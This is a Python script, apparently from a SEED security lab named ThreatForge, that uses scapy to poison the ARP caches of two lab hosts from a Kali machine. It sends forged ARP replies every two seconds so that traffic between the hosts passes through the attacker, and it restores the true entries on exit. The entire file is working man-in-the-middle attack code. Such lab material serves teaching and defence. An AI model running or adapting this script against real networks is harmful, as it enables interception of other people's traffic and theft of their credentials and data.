#!/usr/bin/env python3
"""
ThreatForge - ARP Cache Poisoning Attack
Run this on the ATTACKER machine (Kali, 192.168.137.176).

This tells SEED A that Kali's MAC is SEED B's IP, and tells SEED B that
Kali's MAC is SEED A's IP. Traffic between A and B will then route through
Kali (classic man-in-the-middle setup).

Usage:
    sudo python3 arp_poison.py

Stop with Ctrl+C. IMPORTANT: this script also restores the real ARP entries
on exit so you don't leave the lab network broken.
"""

from scapy.all import ARP, Ether, getmacbyip, sendp
import time
import sys

VICTIM_A_IP = "192.168.137.188"  # SEED A
VICTIM_B_IP = "192.168.137.152"  # SEED B
ATTACKER_IFACE = "eth0"          # from `conf.iface` on your Kali box


def get_mac(ip):
    mac = getmacbyip(ip)
    if mac is None:
        print(f"[!] Could not resolve MAC for {ip}. Is it online and reachable?")
        sys.exit(1)
    return mac


def poison(target_ip, target_mac, spoof_ip):
    """Tell target_ip that spoof_ip lives at OUR mac address.

    Wrapped in an explicit Ethernet frame addressed to target_mac so this is
    a clean unicast send (what a real poisoning tool does), not a broadcast.
    """
    eth = Ether(dst=target_mac)
    arp = ARP(op=2, pdst=target_ip, hwdst=target_mac, psrc=spoof_ip)
    sendp(eth / arp, iface=ATTACKER_IFACE, verbose=False)


def restore(target_ip, target_mac, source_ip, source_mac):
    """Send the TRUE mapping back, 3 times for reliability, to undo the poison."""
    eth = Ether(dst=target_mac)
    arp = ARP(op=2, pdst=target_ip, hwdst=target_mac, psrc=source_ip, hwsrc=source_mac)
    sendp(eth / arp, iface=ATTACKER_IFACE, count=3, verbose=False)


if __name__ == "__main__":
    print(f"[*] Resolving real MAC addresses...")
    mac_a = get_mac(VICTIM_A_IP)
    mac_b = get_mac(VICTIM_B_IP)
    print(f"[*] SEED A ({VICTIM_A_IP}) is at {mac_a}")
    print(f"[*] SEED B ({VICTIM_B_IP}) is at {mac_b}")

    print("[*] Starting ARP poisoning. Press Ctrl+C to stop and restore ARP tables.")
    try:
        while True:
            # Tell A that we (Kali) are B
            poison(VICTIM_A_IP, mac_a, VICTIM_B_IP)
            # Tell B that we (Kali) are A
            poison(VICTIM_B_IP, mac_b, VICTIM_A_IP)
            print(".", end="", flush=True)
            time.sleep(2)
    except KeyboardInterrupt:
        print("\n[*] Restoring ARP tables on both victims...")
        restore(VICTIM_A_IP, mac_a, VICTIM_B_IP, mac_b)
        restore(VICTIM_B_IP, mac_b, VICTIM_A_IP, mac_a)
        print("[*] Done. ARP tables restored.")
